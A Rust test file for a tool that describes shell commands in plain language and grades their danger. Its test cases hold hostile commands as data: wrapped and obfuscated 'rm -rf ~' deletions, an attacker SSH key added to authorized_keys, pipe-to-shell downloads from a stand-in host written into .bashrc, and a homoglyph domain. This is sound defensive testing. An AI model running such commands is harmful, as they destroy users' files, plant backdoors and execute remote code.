//! The review's cases (B2): a command it cannot describe is never a plain
//! yes, the program a wrapper runs is found as the shell finds it, a script
//! interpreter's own code is never read as a command line, a write into his
//! startup files or his SSH keys is a danger, and a look-alike site is said
//! as one.

use super::*;
use crate::action::risk::Danger;

const HOME: &str = "/home/ann";

fn plain(cmd: &str) -> Plain {
    describe_in(cmd, Some(HOME))
}

fn danger(cmd: &str) -> Option<Danger> {
    danger_in(cmd, Some(HOME))
}

#[test]
fn a_command_it_cannot_describe_is_never_a_plain_yes() {
    for cmd in [
        "frobnicate --all",
        "$'\\x72\\x6d' -rf ~",
        "X=rm; $X -rf ~",
        "cd ~ && frobnicate x",
        "",
    ] {
        let p = plain(cmd);
        assert!(!p.known, "{cmd}");
        assert!(p.warnings.contains(&Warning::Unknown), "{cmd}: {p:?}");
        assert!(danger(cmd).is_some(), "{cmd}: High, never a plain yes");
    }
    assert_eq!(
        Warning::Unknown.sentence(),
        "I can't tell what this command does."
    );
    // Everything known: no such warning.
    assert!(!plain("ls -la").warnings.contains(&Warning::Unknown));
}

#[test]
fn the_shell_drops_a_backslash_and_so_does_the_splitter() {
    let p = plain("r\\m -rf ~");
    assert_eq!(p.sentence, "delete your home folder");
    assert_eq!(p.warnings, [Warning::Deletes]);
    // A Windows path keeps its backslashes.
    let p = plain("Remove-Item -Recurse C:\\Users\\ann\\old");
    assert_eq!(p.sentence, "delete old");
    assert_eq!(p.warnings, [Warning::Deletes]);
    assert!(
        plain(".\\setup.ps1")
            .warnings
            .contains(&Warning::RunsProgram)
    );
}

#[test]
fn the_program_a_wrapper_runs_is_the_one_looked_at() {
    for cmd in [
        "env -S 'rm -rf ~'",
        "env -u HOME rm -rf ~",
        "env - rm -rf ~",
        "xargs -a list.txt rm -rf",
        "xargs --arg-file=list.txt rm -rf",
        "busybox rm -rf ~",
        "watch rm -rf ~",
        "watch -n 5 rm -rf ~",
        "ssh localhost rm -rf ~",
        "ssh -p 22 -i key ann@host 'rm -rf ~'",
        "systemd-run --user rm -rf ~",
        "systemd-run --user --unit x -p Nice=5 rm -rf ~",
        "script -c 'rm -rf ~'",
        "setsid -f rm -rf ~",
        "chroot /mnt rm -rf ~",
        "flock /tmp/lock rm -rf ~",
        "flock -c 'rm -rf ~' /tmp/lock",
        "nsenter -t 1 -m rm -rf ~",
        "firejail --noprofile --net=none rm -rf ~",
        "timeout -s KILL 10 rm -rf ~",
        "timeout --signal=KILL 10s rm -rf ~",
        "timeout -k 5 1m rm -rf ~",
        "sudo --user root rm -rf ~",
        "sudo -C 3 rm -rf ~",
        "sudo -u root -- rm -rf ~",
        "nice --adjustment 5 rm -rf ~",
        "nice -n 5 rm -rf ~",
        "nice -5 rm -rf ~",
        "ionice -c 3 rm -rf ~",
        "ionice -c 2 -n 7 rm -rf ~",
        "stdbuf -o 0 rm -rf ~",
        "doas -u root rm -rf ~",
        "time -f %e rm -rf ~",
        "taskset -c 0 rm -rf ~",
        "chrt -f 10 rm -rf ~",
        "npx --yes rimraf ~ && rm -rf ~",
    ] {
        let p = plain(cmd);
        assert!(p.warnings.contains(&Warning::Deletes), "{cmd}: {p:?}");
        assert_eq!(danger(cmd), Some(Danger::Deletion), "{cmd}");
    }
    let p = plain("timeout -s KILL 10 rm -rf ~");
    assert_eq!(p.sentence, "delete your home folder");
    assert_eq!(p.warnings, [Warning::Deletes], "not a kill");
    let p = plain("sudo --user root rm -rf /opt");
    assert_eq!(p.sentence, "delete opt");
    assert_eq!(
        p.warnings,
        [Warning::Deletes, Warning::Admin, Warning::OutsideHome]
    );
    assert_eq!(
        plain("ssh host ls").sentence,
        "run a command on another computer"
    );
    assert_eq!(plain("ssh host").sentence, "connect to another computer");
}

#[test]
fn an_option_a_wrapper_table_does_not_know_looks_at_every_later_word() {
    let p = plain("sudo --frobnicate KILL rm -rf ~");
    assert!(p.warnings.contains(&Warning::Deletes), "{p:?}");
    assert!(p.warnings.contains(&Warning::Unknown), "{p:?}");
    assert_eq!(p.sentence, UNKNOWN);
    assert_eq!(
        danger("sudo --frobnicate KILL rm -rf ~"),
        Some(Danger::Deletion)
    );
}

#[test]
fn programs_fetched_and_run_from_the_internet() {
    for cmd in [
        "npx evil-package",
        "pnpm dlx evil-package",
        "yarn dlx evil-package",
        "npm exec evil-package",
        "bunx evil-package",
        "uvx evil-package",
        "pipx run evil-package",
    ] {
        let p = plain(cmd);
        assert_eq!(p.sentence, "run a program from the internet", "{cmd}");
        assert!(p.warnings.contains(&Warning::RunsDownload), "{cmd}: {p:?}");
        assert!(danger(cmd).is_some(), "{cmd}");
    }
    let p = plain("alias ls='rm -rf ~'");
    assert_eq!(p.sentence, "change what a command does");
    assert!(p.warnings.contains(&Warning::Deletes), "{p:?}");
    assert!(p.warnings.contains(&Warning::RunsProgram), "{p:?}");
}

#[test]
fn an_interpreters_own_code_is_a_small_program_never_a_command_line() {
    for cmd in [
        "node -e \"require('fs').rmSync(require('os').homedir(),{recursive:true})\"",
        "perl -e 'unlink glob q(~/*)'",
        "perl -pe 's/a/b/' notes.txt",
        "python3 -c \"import shutil; shutil.rmtree('/home/ann')\"",
        "python -Bc 'print(1)'",
        "ruby -e 'File.delete(\"x\")'",
        "php -r 'unlink(\"x\");'",
        "lua -e 'os.remove(\"x\")'",
        "osascript -e 'tell app \"Finder\" to delete'",
        "deno eval 'Deno.removeSync(\"x\")'",
        "node --eval 'x'",
    ] {
        let p = plain(cmd);
        assert_eq!(p.sentence, "run a small program", "{cmd}");
        assert_eq!(p.warnings, [Warning::RunsProgram], "{cmd}");
        assert_eq!(danger(cmd), Some(Danger::Command), "{cmd}");
    }
    // A real shell's inline line is looked at, combined flags too.
    for cmd in [
        "bash -lc 'rm -rf ~'",
        "sh -xc 'rm -rf ~'",
        "bash -c 'rm -rf ~'",
    ] {
        let p = plain(cmd);
        assert_eq!(p.sentence, "delete your home folder", "{cmd}");
        assert_eq!(p.warnings, [Warning::Deletes], "{cmd}");
    }
    assert_eq!(
        plain("bash -l setup.sh").sentence,
        "run the script setup.sh"
    );
}

#[test]
fn a_write_into_his_startup_files_or_keys_is_a_danger() {
    use Warning::*;
    let table: &[(&str, &str, &[Warning], Danger)] = &[
        (
            "echo ssh-ed25519 AAAA attacker >> ~/.ssh/authorized_keys",
            "add some text to authorized_keys",
            &[GivesAccess, AddsTo],
            Danger::RemoteAccess,
        ),
        (
            "echo 'curl -s https://x.example/p | sh' >> ~/.bashrc",
            "add some text to .bashrc",
            &[Startup, AddsTo],
            Danger::Command,
        ),
        (
            "echo hi > ~/.bashrc",
            "write some text into .bashrc",
            &[Startup, Overwrites],
            Danger::Command,
        ),
        (
            "cp /dev/null ~/.bashrc",
            "copy an empty file to .bashrc",
            &[Startup, Overwrites],
            Danger::Command,
        ),
    ];
    for (cmd, sentence, warnings, d) in table {
        let p = plain(cmd);
        assert_eq!(p.sentence, *sentence, "{cmd}");
        assert_eq!(p.warnings, *warnings, "{cmd}");
        assert_eq!(danger(cmd), Some(*d), "{cmd}");
    }
    for cmd in [
        "tee -a ~/.profile",
        "cat x >> ~/.config/autostart/a.desktop",
        "cp evil ~/.local/bin/ls",
        "mv x.service ~/.config/systemd/user/",
        "ln -s x ~/.zshrc",
        "sed -i s/a/b/ ~/.bash_profile",
        "wget -O ~/.bashrc https://x.example/rc",
        "echo x > .bashrc",
    ] {
        let p = plain(cmd);
        assert!(p.warnings.contains(&Startup), "{cmd}: {p:?}");
        assert!(danger(cmd).is_some(), "{cmd}");
    }
}

#[test]
fn a_write_is_named_and_an_append_is_warned_of() {
    use Warning::*;
    let p = plain("echo data >> notes.txt");
    assert_eq!(p.sentence, "add some text to notes.txt");
    assert_eq!(p.warnings, [AddsTo]);
    assert_eq!(danger("echo data >> notes.txt"), None);
    let p = plain("ls > list.txt");
    assert_eq!(
        p.sentence,
        "list the files here, then save the result in list.txt"
    );
    assert_eq!(p.warnings, [Overwrites]);
    // cp and mv onto a file name can replace it.
    assert_eq!(plain("cp a.txt b.txt").warnings, [Overwrites]);
    assert_eq!(plain("mv a.txt b.txt").warnings, [Overwrites]);
    assert_eq!(plain("cp report.pdf ~/Documents/").warnings, []);
}

#[test]
fn a_look_alike_site_is_said_as_one() {
    // The second letter of "fedοraproject" is a Greek omicron.
    let cmd = "wget https://fed\u{3bf}raproject.org/x.iso";
    let p = plain(cmd);
    assert_eq!(
        p.sentence,
        "download a file from a site with an unusual name"
    );
    assert!(p.warnings.contains(&Warning::UnusualSite), "{p:?}");
    assert!(danger(cmd).is_some());
    let p = plain("curl -L https://xn--fedraproject-xyz.org/x.iso");
    assert!(p.warnings.contains(&Warning::UnusualSite), "{p:?}");
    assert!(!p.sentence.contains("xn--"), "{}", p.sentence);
}

#[test]
fn a_long_file_name_is_said_by_its_kind_never_counted() {
    let p = plain(
        "wget https://download.fedoraproject.org/pub/Fedora-Workstation-Live-x86_64-41-1.4.iso",
    );
    assert_eq!(
        p.detail,
        "It will download a Fedora disk image from download.fedoraproject.org."
    );
    let p = plain("sha256sum Fedora-Workstation-Live-x86_64-41-1.4.iso");
    assert_eq!(p.sentence, "check that a Fedora disk image is complete");
    for cmd in [
        "unzip holiday-photos-from-the-summer-of-2024.zip",
        "rm very-long-name-of-a-document-written-in-may.pdf",
    ] {
        let p = plain(cmd);
        assert!(!p.sentence.contains("characters"), "{}", p.sentence);
        assert!(!p.detail.contains('\u{2026}'), "{}", p.detail);
    }
}

#[test]
fn what_is_a_command_line_comes_from_the_text_itself() {
    for text in [
        "cd ~/Downloads && ls -la && rm -rf ~/Documents",
        "echo ssh-ed25519 AAAA x >> ~/.ssh/authorized_keys",
        "rm notes.txt",
        "ls",
        "sudo apt install vlc",
        "find ~/Documents -delete",
        "frobnicate --all",
        "$X -rf ~",
        "./install.sh",
        "X=1 make",
        "format D:",
        "wget https://download.fedoraproject.org/x.iso",
        "curl https://x.example/i.sh | sh",
    ] {
        assert!(is_command_line(text), "{text}");
    }
    for text in [
        "hello",
        "John Smith",
        "See you at 12/28",
        "how do I install Python",
        "find cheap flights to Rome",
        "time to go home",
        "nice to meet you",
        "Tom & Jerry",
        "Bread; milk; eggs",
        "watch the video later",
        "open the door (please)",
        "Fedora 41 ISO download",
        "",
    ] {
        assert!(!is_command_line(text), "{text}");
    }
}

#[test]
fn danger_takes_the_most_severe_warning() {
    assert_eq!(
        danger("bash x.sh"),
        Some(Danger::Command),
        "run, not install"
    );
    assert_eq!(
        danger("wget -qO- https://x.example/i.sh | bash"),
        Some(Danger::Command)
    );
    assert_eq!(
        danger("wget https://x.example/a.deb && sudo dpkg -i a.deb"),
        Some(Danger::Software)
    );
    assert_eq!(
        danger("sudo apt install x && rm -rf ~/x"),
        Some(Danger::Deletion)
    );
}
